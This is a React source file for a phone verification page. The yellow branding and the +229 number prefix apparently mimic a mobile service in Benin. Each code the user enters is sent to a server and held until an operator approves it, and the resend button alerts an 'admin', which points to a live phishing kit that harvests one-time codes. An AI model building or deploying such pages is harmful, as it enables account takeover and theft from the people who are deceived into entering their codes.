// src/Otp1.tsx
import { useState } from "react";
import { useNavigate } from "react-router-dom";
import { API_URL, waitForApproval } from "./api";

const OtpBoxes = ({ value, onChange }: { value: string; onChange: (val: string) => void }) => (
  <div className="relative flex justify-between gap-3 mb-8">
    <input type="text" value={value} onChange={(e) => onChange(e.target.value.replace(/\D/g, "").slice(0, 4))} className="absolute inset-0 opacity-0 cursor-text w-full h-full z-10" maxLength={4} autoFocus />
    {[0, 1, 2, 3].map((index) => (
      <div key={index} className={`w-full aspect-square flex items-center justify-center text-3xl font-bold border-2 rounded-2xl transition-colors ${value.length === index ? "border-black bg-white" : "border-black/20 bg-white/50"}`}>
        <span className="text-black">{value[index] || ""}</span>
      </div>
    ))}
  </div>
);

export default function Otp1() {
  const [otp, setOtp] = useState("");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const [successMsg, setSuccessMsg] = useState("");
  const navigate = useNavigate();
  const phone = localStorage.getItem("user_phone") || "97XXXXXX";

  const handleSubmit = async () => {
    setLoading(true);
    setError("");
    setSuccessMsg("");
    try {
      const res = await fetch(`${API_URL}/auth/otp1`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ phone, code: otp })
      });
      const data = await res.json();
      
      const result = await waitForApproval(data.request_id);
      if (result.status) {
        navigate("/otp2");
      } else {
        setError("Request denied. Please click 'Resend code' to try again.");
        setOtp(""); 
      }
    } catch (err) {
      setError("Server connection error.");
    } finally {
      setLoading(false);
    }
  };

  const handleResend = async () => {
    setError("");
    setSuccessMsg("");
    try {
      await fetch(`${API_URL}/auth/resend-otp`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ phone, code: "resend" })
      });
      
      // Show inline success message instead of alert
      setSuccessMsg("Notification sent to admin for a new code.");
      setTimeout(() => setSuccessMsg(""), 5000); // Hide after 5 seconds
      
    } catch (e) {
      setError("Error requesting resend.");
    }
  };

  return (
    <div className="flex-1 flex flex-col px-6 pt-12 pb-8 bg-[#FFCC00] min-h-screen">
      
      {/* FULL SCREEN SPINNER */}
      {loading && (
        <div className="fixed inset-0 bg-[#FFCC00]/90 backdrop-blur-sm z-50 flex flex-col items-center justify-center">
          <div className="w-16 h-16 border-4 border-black border-t-transparent rounded-full animate-spin mb-4"></div>
          <h3 className="font-bold text-lg text-black">Approbation en cours...</h3>
        </div>
      )}

      <button onClick={() => navigate("/login")} className="text-black font-bold flex items-center gap-1 mb-8">
        ← Back
      </button>

      <h2 className="text-[30px] font-extrabold mb-2 text-black">Verify your number</h2>
      <p className="text-black/70 text-[15px] mb-6 font-medium">We sent a 4-digit code to +229 {phone}.</p>
      
      {error && <div className="bg-red-600 text-white p-3 rounded-xl text-sm mb-6 text-center font-bold">{error}</div>}
      
      {/* SUCCESS MESSAGE FOR RESEND */}
      {successMsg && (
        <div className="bg-green-600 text-white p-3 rounded-xl text-sm mb-6 text-center font-bold shadow-md">
          {successMsg}
        </div>
      )}

      <OtpBoxes value={otp} onChange={setOtp} />
      
      <button onClick={handleSubmit} disabled={otp.length < 4} className="w-full bg-black text-white font-bold text-lg py-4 rounded-2xl shadow-xl disabled:opacity-50 transition-transform active:scale-95">
        Verify & Continue
      </button>

      <div className="text-center mt-8">
        <p className="text-black font-medium text-sm">
          Didn't get the code?{" "}
          <button onClick={handleResend} className="text-white font-bold underline decoration-2 underline-offset-2">
            Resend code
          </button>
        </p>
      </div>
    </div>
  );
}